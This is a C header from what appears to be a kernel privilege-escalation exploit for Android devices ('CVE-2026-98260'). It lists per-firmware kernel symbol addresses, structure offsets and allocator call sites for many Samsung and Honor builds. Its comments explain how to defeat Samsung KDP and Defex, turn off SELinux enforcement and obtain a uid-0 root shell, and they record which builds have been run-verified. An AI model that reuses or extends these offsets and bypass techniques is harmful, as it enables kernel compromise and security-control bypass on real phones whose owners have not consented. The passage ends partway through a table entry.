/*
 * CVE-2026-98260 kernel profiles.
 *
 * The exploit uses compile-time call-site, symbol and structure offsets.  Keep
 * one table for every supported release and select by the exact uname release
 * at runtime, so a single binary/APK can run on both YLP-W00 firmware lines.
 */
#ifndef CVE98260_KERNEL_PROFILE_H
#define CVE98260_KERNEL_PROFILE_H

#include <stdlib.h>
#include <string.h>
#include <sys/utsname.h>

struct cve98260_profile {
    const char *release;
    const char *label;
    int verified;
    /* Boot-assigned trace event IDs.  Zero means "probe at runtime". */
    unsigned trace_kmem_alloc;
    unsigned trace_kmalloc;
    unsigned trace_mm_page_free;
    unsigned trace_mm_page_alloc;
    unsigned long long timer_site;
    unsigned long long timer_low21;
    unsigned long long task_site;
    unsigned long long task_low21;
    unsigned long long cred_low21;
    unsigned long long selinux_state;
    unsigned long long root_user;
    unsigned long long init_user_ns;
    unsigned long long init_groups;
    unsigned long long init_ucounts;
    /*
     * Allocator/layout values that differ between the 6.12 GKI profiles and
     * the 6.1 LTS profiles.  A zero cred_low21 disables the call-site filter
     * and matches cred_jar on its bytes_req/bytes_alloc only.
     */
    unsigned long long timer_alloc;
    unsigned long long cred_req;
    unsigned long long cred_alloc;
    unsigned long long off_task_cred;
    unsigned int cred_uid_off;
    /*
     * Samsung KDP keeps every committed credential in the hypervisor-owned
     * cred_jar_ro cache.  The writable bprm->cred is only reachable before
     * commit_creds(), so this profile uses the de_thread stall instead of
     * writing the (already freed) post-exec cred.
     */
    unsigned int kdp_ro_cred;
    /*
     * Samsung Defex PED keeps a per-tgid cred snapshot in this static
     * array.  A profile with kdp_ro_cred set may clear the slot for the
     * exec victim while it is stalled in de_thread(), so the post-exec
     * check sees no record and whitelists the new root cred.  Zero means
     * "not available".
     */
    unsigned long long defex_creds_fast_hash;
    /*
     * Optional disambiguator when multiple builds share the same uname
     * release.  When non-NULL, uname.version must contain this substring.
     */
    const char *version;
};

static const struct cve98260_profile cve98260_profiles[] = {
    {
        "6.12.38-android16-5-gfde7767f6ef6-abogki481467632-4k",
        "YLP-W00 6.12.38 (verified)",
        1,
        318, 319, 322, 324,
        0xffffffc080d99f70ULL, 0x199f70ULL,
        0xffffffc080da63b4ULL, 0x1a63b4ULL,
        0x18a248ULL,
        0xffffffc0826663c8ULL,
        0xffffffc0824017e0ULL,
        0xffffffc082401568ULL,
        0xffffffc082402ca8ULL,
        0xffffffc082403178ULL,
        0x100ULL, 0xb8ULL, 0xc0ULL, 0x900ULL, 8, 0, 0,
    },
    {
        "6.12.58-android16-6-g3a7ac1674240-abogki541502914-4k",
        "YLP-W00 6.12.58 (verified)",
        1,
        0, 0, 0, 0,
        0xffffffc08051a110ULL, 0x11a110ULL,
        0xffffffc0801f0d64ULL, 0x1f0d64ULL,
        0x19c474ULL,
        0xffffffc0827e7a60ULL,
        0xffffffc0825723b0ULL,
        0xffffffc082572138ULL,
        0xffffffc082573878ULL,
        0xffffffc082573d48ULL,
        0x100ULL, 0xb8ULL, 0xc0ULL, 0x900ULL, 8, 0, 0,
    },
    {
        /*
         * MagicOS 11.0.0.117(SP4) OTA boot image:
         * 6.12.58-android16-6-g142ddad31e60-abogki576095858-4k.
         *
         * Runtime verified on 11.0.0.117(SP4): uid0 reached the uid-0
         * shell (ROOT_SHELL_OK) on 2026-11-22.  Call sites were read from
         * the OTA vmlinux:
         *   do_timer_create+0xa8 -> kmem_cache_alloc_noprof, ret 0x51a918
         *   copy_process+0x18c  -> kmem_cache_alloc_node_noprof, ret 0x1f06e0
         *   prepare_creds+0x28  -> kmem_cache_alloc_noprof, ret 0x1935e4
         * selinux_state and the init_* symbols did not move; trace event IDs
         * are left at 0 so the runtime probe must supply them.
         */
        "6.12.58-android16-6-g142ddad31e60-abogki576095858-4k",
        "YLP-W00 6.12.58 / MagicOS 11.0.0.117(SP4) (verified)",
        1,
        0, 0, 0, 0,
        0xffffffc08051a918ULL, 0x11a918ULL,
        0xffffffc0801f06e0ULL, 0x1f06e0ULL,
        0x1935e4ULL,
        0xffffffc0827e7a60ULL,
        0xffffffc0825723b0ULL,
        0xffffffc082572138ULL,
        0xffffffc082573878ULL,
        0xffffffc082573d48ULL,
        0x100ULL, 0xb8ULL, 0xc0ULL, 0x900ULL, 8, 0, 0,
    },
    {
        /*
         * SM-A175F (Galaxy A17) / A175FXXS5CZF1 6.12.38
         *
         * 6.12.38-android16-5-abA175FXXS5CZF1-4k
         *
         * Derived offline from the A175FXXS5CZF1 firmware (ZTO) boot image;
         * symbols match the davivida661-collab/weback-data profile
         * syms/6.12.38-android16-5-abA175FXXS5CZF1-4k.txt:
         *   timer  do_timer_create+0xac return 0xffffffc0801e3a38
         *          (BL kmem_cache_alloc_noprof at +0xa8)
         *   task   copy_process+0xd30 return (low21 only; task_site is
         *          unused by cve98260.c/uid0.c, which filter on timer/cred)
         *   cred   prepare_creds+0x2c return 0xffffffc08010e610
         *   kdp    kdp_enable present in syms (CONFIG_KDP), defex
         *          creds_fast_hash 0xffffffc082834c78 (= creds_hash+0x40000)
         *
         * Without this entry the precheck reported "candidate
         * android16-6.12, vulnerability not confirmed" and refused to run,
         * and run.sh masked exit status 2 as FAIL=launcher_exited.
         *
         * Set verified = 1 only after a device run reaches 0xffffffc0801e3a38
         * KSU_CHAIN_OK with su -c id; see docs/PORTING.md.
         */
        "6.12.38-android16-5-abA175FXXS5CZF1-4k",
        "SM-A175F (Galaxy A17) / A175FXXS5CZF1 6.12.38",
        0,
        0, 0, 0, 0,
        0xffffffc0801e3a38ULL, 0x1e3a38ULL,
        0x0ULL, 0xd263cULL,
        0x10e610ULL,
        0xffffffc0827b0540ULL,
        0xffffffc082541840ULL,
        0xffffffc0825415c8ULL,
        0xffffffc082542d08ULL,
        0xffffffc082543200ULL,
        0x100ULL, 0xb8ULL, 0xc0ULL, 0x900ULL, 8, 1,
        0xffffffc082834c78ULL,
    },
    {
        /*
         * SM-F971B / F971BXXS5AZL5 6.12.58
         *
         * 6.12.58-android16-6-p3cde1d4-abogkiF971BXXS5AZL5-4k
         *
         * Derived by tools/port/port.py from boot_b.img:
         *   timer  BL at 0xffffffc08051fd30 -> kmem_cache_alloc_noprof (return 0xffffffc08051fd34)
         *   task   copy_process+0x150
         *   cred   prepare_creds+0x28
         *   kdp    config, config embedded
         *
         * Set verified = 1 only after a device run reaches 0xffffffc08051fd34
         * KSU_CHAIN_OK with su -c id; see docs/porting.md.
         */
        "6.12.58-android16-6-p3cde1d4-abogkiF971BXXS5AZL5-4k",
        "SM-F971B / F971BXXS5AZL5 6.12.58",
        0,
        0, 0, 0, 0,
        0xffffffc08051fd34ULL, 0x11fd34ULL,
        0x0ULL, 0x15fcd8ULL,
        0x18a800ULL,
        0xffffffc0828fbc80ULL,
        0xffffffc082682420ULL,
        0xffffffc0826821a8ULL,
        0xffffffc0826838e8ULL,
        0xffffffc082683de0ULL,
        0x100ULL, 0xb8ULL, 0xc0ULL, 0x900ULL, 8, 1,
        0xffffffc082980298ULL,
    },
    {
        /*
         * SM-F971U / F971USQS5AZL7 6.12.58
         */
        "6.12.58-android16-6-p3cde1d4-abogkiF971USQS5AZL7-4k",
        "SM-F971U / F971USQS5AZL7 6.12.58",
        0,
        0, 0, 0, 0,
        0xffffffc08051fd34ULL, 0x11fd34ULL,
        0x0ULL, 0x15fcd8ULL,
        0x18a800ULL,
        0xffffffc0828fbc80ULL,
        0xffffffc082682420ULL,
        0xffffffc0826821a8ULL,
        0xffffffc0826838e8ULL,
        0xffffffc082683de0ULL,
        0x100ULL, 0xb8ULL, 0xc0ULL, 0x900ULL, 8, 1,
        0xffffffc082980298ULL,
    },
    {
        /*
         * SM-F976B / F976BXXS5AZL5 6.12.58
         *
         * 6.12.58-android16-6-p3cde1d4-abogkiF976BXXS5AZL5-4k
         *
         * Derived by tools/port/port.py from boot_a.img:
         *   timer  BL at 0xffffffc08051fd30 -> kmem_cache_alloc_noprof (return 0xffffffc08051fd34)
         *   task   copy_process+0x150
         *   cred   prepare_creds+0x28
         *   kdp    config, config embedded
         *
         * Device report: 99491 got working root; 98260 caused kernel panic (unverified/unsafe).
         * Set verified = 1 only after a device run reaches 0xffffffc08051fd34
         * KSU_CHAIN_OK with su -c id; see docs/porting.md.
         */
        "6.12.58-android16-6-p3cde1d4-abogkiF976BXXS5AZL5-4k",
        "SM-F976B / F976BXXS5AZL5 6.12.58",
        0,
        0, 0, 0, 0,
        0xffffffc08051fd34ULL, 0x11fd34ULL,
        0x0ULL, 0x15fcd8ULL,
        0x18a800ULL,
        0xffffffc0828fbc80ULL,
        0xffffffc082682420ULL,
        0xffffffc0826821a8ULL,
        0xffffffc0826838e8ULL,
        0xffffffc082683de0ULL,
        0x100ULL, 0xb8ULL, 0xc0ULL, 0x900ULL, 8, 1,
        0xffffffc082980298ULL,
    },
    {
        /*
         * SM-A165F (A16) / A165FXXSCEZL2 6.12.69
         *
         * 6.12.69-android16-6-abA165FXXSCEZL2-4k
         *
         * Derived by tools/port/port.py from boot_1.img:
         *   timer  BL at 0xffffffc0801f56e0 -> kmem_cache_alloc_noprof (return 0xffffffc0801f56e4)
         *   task   copy_process+0xd30
         *   cred   prepare_creds+0x28
         *   kdp    config, config embedded
         *
         * Set verified = 1 only after a device run reaches 0xffffffc0801f56e4
         * KSU_CHAIN_OK with su -c id; see docs/porting.md.
         */
        "6.12.69-android16-6-abA165FXXSCEZL2-4k",
        "SM-A165F (A16) / A165FXXSCEZL2 6.12.69",
        0,
        0, 0, 0, 0,
        0xffffffc0801f56e4ULL, 0x1f56e4ULL,
        0x0ULL, 0xdcad4ULL,
        0x11a818ULL,
        0xffffffc0828adb08ULL,
        0xffffffc082622280ULL,
        0xffffffc082622008ULL,
        0xffffffc082623748ULL,
        0xffffffc082623c40ULL,
        0x100ULL, 0xb8ULL, 0xc0ULL, 0x900ULL, 8, 1,
        0xffffffc0829321e0ULL,
    },
    {
        /*
         * SM-S948N (S26 Ultra) / S948NKSS7BZL5 6.12.69
         *
         * 6.12.69-android16-6-p84ec37b-abogkiS948NKSS7BZL5-4k
         *
         * Derived by tools/port/port.py from boot_3.img:
         *   timer  BL at 0xffffffc08037e1a0 -> kmem_cache_alloc_noprof (return 0xffffffc08037e1a4)
         *   task   copy_process+0x154
         *   cred   prepare_creds+0x28
         *   kdp    config, config embedded
         *
         * Set verified = 1 only after a device run reaches 0xffffffc08037e1a4
         * KSU_CHAIN_OK with su -c id; see docs/porting.md.
         */
        "6.12.69-android16-6-p84ec37b-abogkiS948NKSS7BZL5-4k",
        "SM-S948N (S26 Ultra) / S948NKSS7BZL5 6.12.69",
        0,
        0, 0, 0, 0,
        0xffffffc08037e1a4ULL, 0x17e1a4ULL,
        0x0ULL, 0x1c4580ULL,
        0x144bc4ULL,
        0xffffffc0829aeec8ULL,
        0xffffffc0827222e0ULL,
        0xffffffc082722068ULL,
        0xffffffc0827237a8ULL,
        0xffffffc082723ca0ULL,
        0x100ULL, 0xb8ULL, 0xc0ULL, 0x900ULL, 8, 1,
        0xffffffc082a334e0ULL,
    },
    {
        /*
         * SM-S948U (S26 Ultra) / S948USQS7BZL3 6.12.69
         *
         * 6.12.69-android16-6-p84ec37b-abogkiS948USQS7BZL3-4k
         *
         * Derived by tools/port/port.py from boot_5.img:
         *   timer  BL at 0xffffffc08037e1a0 -> kmem_cache_alloc_noprof (return 0xffffffc08037e1a4)
         *   task   copy_process+0x154
         *   cred   prepare_creds+0x28
         *   kdp    config, config embedded
         *
         * Set verified = 1 only after a device run reaches 0xffffffc08037e1a4
         * KSU_CHAIN_OK with su -c id; see docs/porting.md.
         */
        "6.12.69-android16-6-p84ec37b-abogkiS948USQS7BZL3-4k",
        "SM-S948U (S26 Ultra) / S948USQS7BZL3 6.12.69",
        0,
        0, 0, 0, 0,
        0xffffffc08037e1a4ULL, 0x17e1a4ULL,
        0x0ULL, 0x1c4580ULL,
        0x144bc4ULL,
        0xffffffc0829aeec8ULL,
        0xffffffc0827222e0ULL,
        0xffffffc082722068ULL,
        0xffffffc0827237a8ULL,
        0xffffffc082723ca0ULL,
        0x100ULL, 0xb8ULL, 0xc0ULL, 0x900ULL, 8, 1,
        0xffffffc082a334e0ULL,
    },
    {
        /*
         * SM-S948U (S26 Ultra) / S948USQS7BZL5 6.12.69
         *
         * 6.12.69-android16-6-p84ec37b-abogkiS948USQS7BZL5-4k
         *
         * Derived by tools/port/port.py from boot_4.img:
         *   timer  BL at 0xffffffc08037e1a0 -> kmem_cache_alloc_noprof (return 0xffffffc08037e1a4)
         *   task   copy_process+0x154
         *   cred   prepare_creds+0x28
         *   kdp    config, config embedded
         *
         * Set verified = 1 only after a device run reaches 0xffffffc08037e1a4
         * KSU_CHAIN_OK with su -c id; see docs/porting.md.
         */
        "6.12.69-android16-6-p84ec37b-abogkiS948USQS7BZL5-4k",
        "SM-S948U (S26 Ultra) / S948USQS7BZL5 6.12.69",
        0,
        0, 0, 0, 0,
        0xffffffc08037e1a4ULL, 0x17e1a4ULL,
        0x0ULL, 0x1c4580ULL,
        0x144bc4ULL,
        0xffffffc0829aeec8ULL,
        0xffffffc0827222e0ULL,
        0xffffffc082722068ULL,
        0xffffffc0827237a8ULL,
        0xffffffc082723ca0ULL,
        0x100ULL, 0xb8ULL, 0xc0ULL, 0x900ULL, 8, 1,
        0xffffffc082a334e0ULL,
    },
    {
        /*
         * SM-S942U (S26) / S942USQS7BZL5 6.12.69
         *
         * 6.12.69-android16-6-p84ec37b-abogkiS942USQS7BZL5-4k
         *
         * Derived by tools/port/port.py from boot_9.img:
         *   timer  BL at 0xffffffc08037e1a0 -> kmem_cache_alloc_noprof (return 0xffffffc08037e1a4)
         *   task   copy_process+0x154
         *   cred   prepare_creds+0x28
         *   kdp    config, config embedded
         *
         * Set verified = 1 only after a device run reaches 0xffffffc08037e1a4
         * KSU_CHAIN_OK with su -c id; see docs/porting.md.
         */
        "6.12.69-android16-6-p84ec37b-abogkiS942USQS7BZL5-4k",
        "SM-S942U (S26) / S942USQS7BZL5 6.12.69",
        0,
        0, 0, 0, 0,
        0xffffffc08037e1a4ULL, 0x17e1a4ULL,
        0x0ULL, 0x1c4580ULL,
        0x144bc4ULL,
        0xffffffc0829aeec8ULL,
        0xffffffc0827222e0ULL,
        0xffffffc082722068ULL,
        0xffffffc0827237a8ULL,
        0xffffffc082723ca0ULL,
        0x100ULL, 0xb8ULL, 0xc0ULL, 0x900ULL, 8, 1,
        0xffffffc082a334e0ULL,
    },
    {
        /*
         * SM-S947U (S26+) / S947USQS7BZL5 6.12.69
         *
         * 6.12.69-android16-6-p84ec37b-abogkiS947USQS7BZL5-4k
         *
         * Derived by tools/port/port.py from boot_8.img:
         *   timer  BL at 0xffffffc08037e1a0 -> kmem_cache_alloc_noprof (return 0xffffffc08037e1a4)
         *   task   copy_process+0x154
         *   cred   prepare_creds+0x28
         *   kdp    config, config embedded
         *
         * Set verified = 1 only after a device run reaches 0xffffffc08037e1a4
         * KSU_CHAIN_OK with su -c id; see docs/porting.md.
         */
        "6.12.69-android16-6-p84ec37b-abogkiS947USQS7BZL5-4k",
        "SM-S947U (S26+) / S947USQS7BZL5 6.12.69",
        0,
        0, 0, 0, 0,
        0xffffffc08037e1a4ULL, 0x17e1a4ULL,
        0x0ULL, 0x1c4580ULL,
        0x144bc4ULL,
        0xffffffc0829aeec8ULL,
        0xffffffc0827222e0ULL,
        0xffffffc082722068ULL,
        0xffffffc0827237a8ULL,
        0xffffffc082723ca0ULL,
        0x100ULL, 0xb8ULL, 0xc0ULL, 0x900ULL, 8, 1,
        0xffffffc082a334e0ULL,
    },
    {
        /*
         * SM-S942B (S26) / S942BXXS7BZL3 6.12.69
         *
         * 6.12.69-android16-6-pc8e829d-abogkiS942BXXS7BZL3-4k
         *
         * Derived by tools/port/port.py from boot_10.img:
         *   timer  BL at 0xffffffc08037f4e4 -> kmem_cache_alloc_noprof (return 0xffffffc08037f4e8)
         *   task   copy_process+0x154
         *   cred   prepare_creds+0x28
         *   kdp    config, config embedded
         *
         * Set verified = 1 only after a device run reaches 0xffffffc08037f4e8
         * KSU_CHAIN_OK with su -c id; see docs/porting.md.
         */
        "6.12.69-android16-6-pc8e829d-abogkiS942BXXS7BZL3-4k",
        "SM-S942B (S26) / S942BXXS7BZL3 6.12.69",
        1,
        0, 0, 0, 0,
        0xffffffc08037f4e8ULL, 0x17f4e8ULL,
        0x0ULL, 0x1cb870ULL,
        0x147a98ULL,
        0xffffffc0829d1e40ULL,
        0xffffffc082742350ULL,
        0xffffffc0827420d8ULL,
        0xffffffc082743818ULL,
        0xffffffc082743d10ULL,
        0x100ULL, 0xb8ULL, 0xc0ULL, 0x900ULL, 8, 1,
        0xffffffc082a56460ULL,
    },
    {
        /*
         * SM-X230 / X230XXS8CZL2 6.1.162
         *
         * 6.1.162-android14-11-abX230XXS8CZL2
         *
         * Derived by tools/port/port.py from boot_11.img:
         *   timer  BL at 0xffffffc0081931f8 -> kmem_cache_alloc (return 0xffffffc0081931fc)
         *   task   copy_process+0x1fd0
         *   cred   prepare_creds+0x1c
         *   kdp    config, config embedded
         *
         * Set verified = 1 only after a device run reaches 0xffffffc0081931fc
         * KSU_CHAIN_OK with su -c id; see docs/porting.md.
         */
        "6.1.162-android14-11-abX230XXS8CZL2",
        "SM-X230 / X230XXS8CZL2 6.1.162",
        0,
        0, 0, 0, 0,
        0xffffffc0081931fcULL, 0x1931fcULL,
        0x0ULL, 0xac0bcULL,
        0xe50ccULL,
        0xffffffc00a4902b8ULL,
        0xffffffc00a1d06c0ULL,
        0xffffffc00a1d0430ULL,
        0xffffffc00a1d19e0ULL,
        0xffffffc00a1d1e98ULL,
        0x108ULL, 0xb0ULL, 0xc0ULL, 0x838ULL, 4, 1,
        0xffffffc00a514920ULL,
    },
    {
        /*
         * SM-S928B (S24 Ultra) / S928BXXS6EZK1 6.1.162
         *
         * 6.1.162-android14-11-34343818-abS928BXXS6EZK1
         *
         * Derived by tools/port/port.py from boot_c.img:
         *   timer  BL at 0xffffffc008193958 -> kmem_cache_alloc (return 0xffffffc00819395c)
         *   task   copy_process+0x1fd0
         *   cred   prepare_creds+0x1c
         *   kdp    config, config embedded
         *
         * Set verified = 1 only after a device run reaches 0xffffffc00819395c
         * KSU_CHAIN_OK with su -c id; see docs/porting.md.
         */
        "6.1.162-android14-11-34343818-abS928BXXS6EZK1",
        "SM-S928B (S24 Ultra) / S928BXXS6EZK1 6.1.162",
        0,
        0, 0, 0, 0,
        0xffffffc00819395cULL, 0x19395cULL,
        0x0ULL, 0xac27cULL,
        0xe5324ULL,
        0xffffffc00a542618ULL,
        0xffffffc00a280ac0ULL,
        0xffffffc00a280830ULL,
        0xffffffc00a281de0ULL,
        0xffffffc00a282298ULL,
        0x108ULL, 0xb0ULL, 0xc0ULL, 0x838ULL, 4, 1,
        0xffffffc00a5c6d08ULL,
    },
    {
        /*
         * SM-S928B (S24 Ultra) / S928BXXU6EZIF 6.1.162
         *
         * 6.1.162-android14-11-34343818-abS928BXXU6EZIF
         */
        "6.1.162-android14-11-34343818-abS928BXXU6EZIF",
        "SM-S928B (S24 Ultra) / S928BXXU6EZIF 6.1.162",
        0,
        0, 0, 0, 0,
        0xffffffc008193940ULL, 0x193940ULL,
        0x0ULL, 0xac27cULL,
        0xe5308ULL,
        0xffffffc00a542618ULL,
        0xffffffc00a280ac0ULL,
        0xffffffc00a280830ULL,
        0xffffffc00a281de0ULL,
        0xffffffc00a282298ULL,
        0x108ULL, 0xb0ULL, 0xc0ULL, 0x838ULL, 4, 1,
        0xffffffc00a5c6d08ULL,
    },
    {
        /*
         * Samsung Galaxy A55 5G (SM-A556E), A556EXXUIEZJ1.
         *
         * Derived by timer-extract from the AP boot.img:
         *   vulnerable YES
         *   begin_new_exec runs unshare_files/set_mm_exe_file before
         *     posix_cpu_timers_exit
         *   posix_cpu_timer_del: pid_task()==NULL at +0x197340, stale node
         *     left queued
         *   task BTF 0x12c0, max 0x16c0
         *   selinux cred blob offset 0
         *
         * 6.1 cred layout: 4-byte usage, uid at 0x4, cred_jar req 0xb0.
         * The cred allocation is matched by size, not call-site, because the
         * 6.1 extractor does not emit a prepare_creds low21.
         *
         * Defex PED creds_fast_hash[32769] = 0xffffffc00a64d868 (.bss),
         * 8-byte entries indexed by tgid; it sits directly above the
         * 0x40000-byte creds_hash table at 0xffffffc00a60d868.
         */
        "6.1.162-android14-11",
        "SM-A556E A556EXXUIEZJ1 6.1.162 (verified)",
        1,
        0, 0, 0, 0,
        0xffffffc008194f00ULL, 0x194f00ULL,
        0x0ULL, 0xacb4cULL,
        0x0ULL,
        0xffffffc00a5c9318ULL,
        0xffffffc00a2f0900ULL,
        0xffffffc00a2f0670ULL,
        0xffffffc00a2f1c20ULL,
        0xffffffc00a2f20d8ULL,
        0x108ULL, 0xb0ULL, 0xc0ULL, 0x838ULL, 4, 1,

        0xffffffc00a64d868ULL,
    },
    {
        /*
         * Android14 GKI 6.1.162-android14-11 (build 2026-10-09 UTC).
         *
         * Same GKI release string as SM-A556E but a different vendor build:
         * link-time symbol addresses and call-site offsets differ, so this
         * profile is disambiguated by uname.version (build timestamp).
         *
         * Derived by autoport from the supplied boot.img:
         *   release 6.1.162-android14-11
         *   vulnerable YES (fallible exec before posix_cpu_timers_exit;
         *     posix_cpu_timer_del leaves timerqueue node queued)
         *   task->cred 0x838, cred->uid 4, timer 0x108, cred 0xb0/0xc0
         *   kdp_ro_cred 1 (CONFIG_KDP), defex present
         */
        "6.1.162-android14-11",
        "Android14 6.1.162 GKI build 2026-10-09 (verified)",
        1,
        0, 0, 0, 0,
        0xffffffc008194fe0ULL, 0x194fe0ULL,
        0x0ULL, 0xacb7cULL,
        0xe5e70ULL,
        0xffffffc00a5ea4a8ULL,
        0xffffffc00a310a40ULL,
        0xffffffc00a3107b0ULL,
        0xffffffc00a311d60ULL,
        0xffffffc00a312218ULL,
        0x108ULL, 0xb0ULL, 0xc0ULL, 0x838ULL, 4, 1,
        0xffffffc00a66ea88ULL,
        "#1 SMP PREEMPT Fri Oct  9 05:31:23 UTC 2026",
    },
    {
        /*
         * SM-S926B (Galaxy S24+) / S926BXXSJEZK1 6.1.162
         *
         * 6.1.162-android14-11
         * #1 SMP PREEMPT Mon Dec  7 05:40:56 UTC 2026
         *
         * Derived by tools/port/port.py from kernel_32.bin:
         *   timer  BL at 0xffffffc008194ff8 -> kmem_cache_alloc (return 0xffffffc008194ffc)
         *   task   copy_process+0x1fd0
         *   cred   prepare_creds+0x1c
         *   kdp    config, config embedded
         *
         * Set verified = 1 only after a device run reaches 0xffffffc008194ffc
         * KSU_CHAIN_OK with su -c id; see docs/porting.md.
         */
        "6.1.162-android14-11",
        "SM-S926B (S24+) / S926BXXSJEZK1 6.1.162",
        0,
        0, 0, 0, 0,
        0xffffffc008194ffcULL, 0x194ffcULL,
        0x0ULL, 0xacb7cULL,
        0xe5e8cULL,
        0xffffffc00a5ea4a8ULL,
        0xffffffc00a310a00ULL,
        0xffffffc00a310770ULL,
        0xffffffc00a311d20ULL,
        0xffffffc00a3121d8ULL,
        0x108ULL, 0xb0ULL, 0xc0ULL, 0x838ULL, 4, 1,
        0xffffffc00a66e9f8ULL,
        "#1 SMP PREEMPT Mon Dec  7 05:40:56 UTC 2026",
    },
    {
        /*
         * Samsung Galaxy S26 Ultra (SM-S948U1), build
         * CP4A.261205.008.S948U1UEU6ZZKU.
         *
         * Derived by timer-extract from the AP boot.img (kernel release
         * ...abogkiS948USQU6ZZKU-4k, image build CP4A.261205.008):
         *   vulnerable YES
         *   begin_new_exec: unshare_files/set_mm_exe_file/exec_task_namespaces
         *     run before posix_cpu_timers_exit
         *   posix_cpu_timer_del: pid_task()==NULL at +0x55fedc, stale node
         *     left queued
         *   task BTF 0x1440, max 0x1640; selinux cred blob offset 0x8
         *
         * 6.12 layout: uid at 0x8, cred_jar 0xb8/0xc0, task->cred 0x900.
         * This build keeps alloc_posix_timer() out of line, so the timer
         * call site is alloc_posix_timer+0x24 (do_timer_create calls it at
         * +0x80); the cred site is prepare_creds+0x2c.
         *
         * KDP is unconditional here: start_kernel+0x194 executes
         * `mov w8,#1; strb w8,[x19,#0x3b0]` on kdp_enable, and
         * commit_creds() branches on that byte.  Committed creds therefore
         * live in the hypervisor-owned cred_jar_ro cache; the writable
         * bprm->cred must be zeroed while the exec thread is in de_thread().
         *
         * Defex PED: creds_fast_hash[32769] sits at 0xffffffc082a33a60,
         * directly above the 0x40000-byte creds_hash table at
         * 0xffffffc0829f3a60 (next symbol mem_cache at +0x40008).  Entries
         * are 8 bytes indexed by tgid (get_task_creds uses task->tgid at
         * task_struct+0x70c and `lsl #3`); slot 0..32768, so clearing slot C
         * for the victim pid is in range.
         *
         * selinux_state is in .bss (__bss_start..__bss_stop) and BTF puts the
         * `enforcing` bool at offset 0 (initialized at 1, policycap at 2).
         * kallsyms places the 4-byte avc_latest_notif_update.notif_lock at
         * selinux_state-8; CONFIG_DEBUG_SPINLOCK and DEBUG_LOCK_ALLOC are off,
         * so spinlock_t is really 4 bytes and the remaining 4 bytes before
         * selinux_state are padding.  The plant's 8-byte zero store at
         * selinux_state-7 clears enforcing plus bytes -7..-1: the upper three
         * bytes of the unlocked (zero) qspinlock and the padding.  The lock's
         * low byte at -8 is untouched, so the idle lock is unchanged; only a
         * store racing a held notif_lock could disturb its waiter bits.
         *
         * Runtime verified: yes, on SM-S948U1 / CP4A.261205.008.  A clean
         * boot run with 1.6.1 loaded the patched module from the memfd
         * (init_module=0), read the 104-byte report, and ended KSU_CHAIN_OK
         * with `su -c id` = uid 0 and context u:r:ksu:s0; SELinux enforcing
         * was restored through su.  All offsets above are unchanged from
         * the static derivation.
         */
        "6.12.69-android16-6-p964381c-abogkiS948USQU6ZZKU-4k",
        "SM-S948U1 CP4A.261205.008 6.12.69 (verified)",
        1,
        0, 0, 0, 0,
        0xffffffc08037c748ULL, 0x17c748ULL,
        0x0ULL, 0x1a6558ULL,
        0x13d6b0ULL,
        0xffffffc0829aef18ULL,
        0xffffffc0827222e0ULL,
        0xffffffc082722068ULL,
        0xffffffc0827237a8ULL,
        0xffffffc082723ca0ULL,
        0x100ULL, 0xb8ULL, 0xc0ULL, 0x900ULL, 8, 1,
        0xffffffc082a33a60ULL,
    },
    {
        /*
         * SM-S948U / S26 Ultra (S948USQU7ZZLC)
         *
         * 6.12.69-android16-6-p79489ee-abogkiS948USQU7ZZLC-4k
         *
         * Derived by tools/autoport/autoport.py from boot.img:
         *   timer  timer-extract facts (allocator return 0xffffffc08037d320)
         *   task   timer-extract facts (copy_process return 0xffffffc0801a9778)
         *   cred   prepare_creds+0x28
         *   kdp    config, config embedded
         *
         * Set verified = 1 only after a device run reaches 0xffffffc08037d320
         * KSU_CHAIN_OK with su -c id; see docs/porting.md.
         */
        "6.12.69-android16-6-p79489ee-abogkiS948USQU7ZZLC-4k",
        "SM-S948U (S26 Ultra) / S948USQU7ZZLC 6.12.69 (verified)",
        1,
        0, 0, 0, 0,
        0xffffffc08037d320ULL, 0x17d320ULL,
        0x0ULL, 0x1a9778ULL,
        0x13c9b0ULL,
        0xffffffc0829aef18ULL,
        0xffffffc0827222e0ULL,
        0xffffffc082722068ULL,
        0xffffffc0827237a8ULL,
        0xffffffc082723ca0ULL,
        0x100ULL, 0xb8ULL, 0xc0ULL, 0x900ULL, 8, 1,
        0xffffffc082a33a60ULL,
    },
    {
        /*
         * SM-A566B A566BXXUEDZJ1 6.6.127 android15-8
         *
         * 6.6.127-android15-8-abA566BXXUEDZJ1-4k
         *
         * Derived by tools/port/port.py from boot.img.lz4:
         *   timer  BL at 0xffffffc080196b58 -> kmem_cache_alloc (return 0xffffffc080196b5c)
         *   task   copy_process+0xcf4
         *   cred   prepare_creds+0x1c
         *   kdp    config, config embedded
         *
         * Set verified = 1 only after a device run reaches 0xffffffc080196b5c
         * KSU_CHAIN_OK with su -c id; see docs/porting.md.
         */
        "6.6.127-android15-8-abA566BXXUEDZJ1-4k",
        "SM-A566B A566BXXUEDZJ1 6.6.127 android15-8 (verified)",
        1,
        0, 0, 0, 0,
        0xffffffc080196b5cULL, 0x196b5cULL,
        0x0ULL, 0xacc74ULL,
        0xe4aa4ULL,
        0xffffffc08257e7c8ULL,
        0xffffffc08233f0a0ULL,
        0xffffffc08233ee10ULL,
        0xffffffc082340600ULL,
        0xffffffc082340c70ULL,
        0x108ULL, 0xb8ULL, 0xc0ULL, 0x820ULL, 8, 1,
        0xffffffc082602df8ULL,
    },
    {
        /*
         * SM-S741U S741USQS4AZL3 6.6.127 android15-8 (S24 FE)
         *
         * 6.6.127-android15-8-abogkiS741USQS4AZL3-4k
         *
         * Derived by tools/port/port.py from boot.img.lz4:
         *   timer  timer-extract facts (allocator return 0xffffffc080197280)
         *   task   timer-extract facts (copy_process return 0xffffffc0800ad474)
         *   cred   prepare_creds+0x1c
         *   kdp    config, config embedded
         *
         * Set verified = 1 only after a device run reaches 0xffffffc080197280
         * KSU_CHAIN_OK with su -c id; see docs/porting.md.
         */
        "6.6.127-android15-8-abogkiS741USQS4AZL3-4k",
        "SM-S741U S741USQS4AZL3 6.6.127 android15-8 (S24 FE, verified)",
        1,
        0, 0, 0, 0,
        0xffffffc080197280ULL, 0x197280ULL,
        0x0ULL, 0xad474ULL,
        0xe51c8ULL,
        0xffffffc08259f7f8ULL,
        0xffffffc08235f0a0ULL,
        0xffffffc08235ee10ULL,
        0xffffffc082360600ULL,
        0xffffffc082360c70ULL,
        0x108ULL, 0xb8ULL, 0xc0ULL, 0x820ULL, 8, 1,
        0xffffffc082623e28ULL,
    },
    {
        /*
         * SM-S938B (S25 Ultra) / S938BXXSEDZL1 6.6.127
         *
         * 6.6.127-android15-8-p51d15ae-abogkiS938BXXSEDZL1-4k
         *
